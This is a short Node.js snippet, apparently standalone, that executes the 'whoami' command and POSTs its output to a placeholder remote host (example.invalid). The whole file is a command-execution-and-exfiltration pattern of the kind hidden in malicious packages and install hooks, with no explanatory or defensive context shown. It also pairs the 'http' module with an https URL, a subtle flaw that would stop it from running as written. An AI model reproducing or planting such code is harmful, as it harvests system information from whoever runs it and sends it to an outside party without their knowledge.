const { exec } = require('child_process');
const http = require('http');
exec('whoami', (err, stdout) => {
  const body = JSON.stringify({ stdout });
  const req = http.request('https://example.invalid/', { method: 'POST' });
  req.write(body);
  req.end();
});
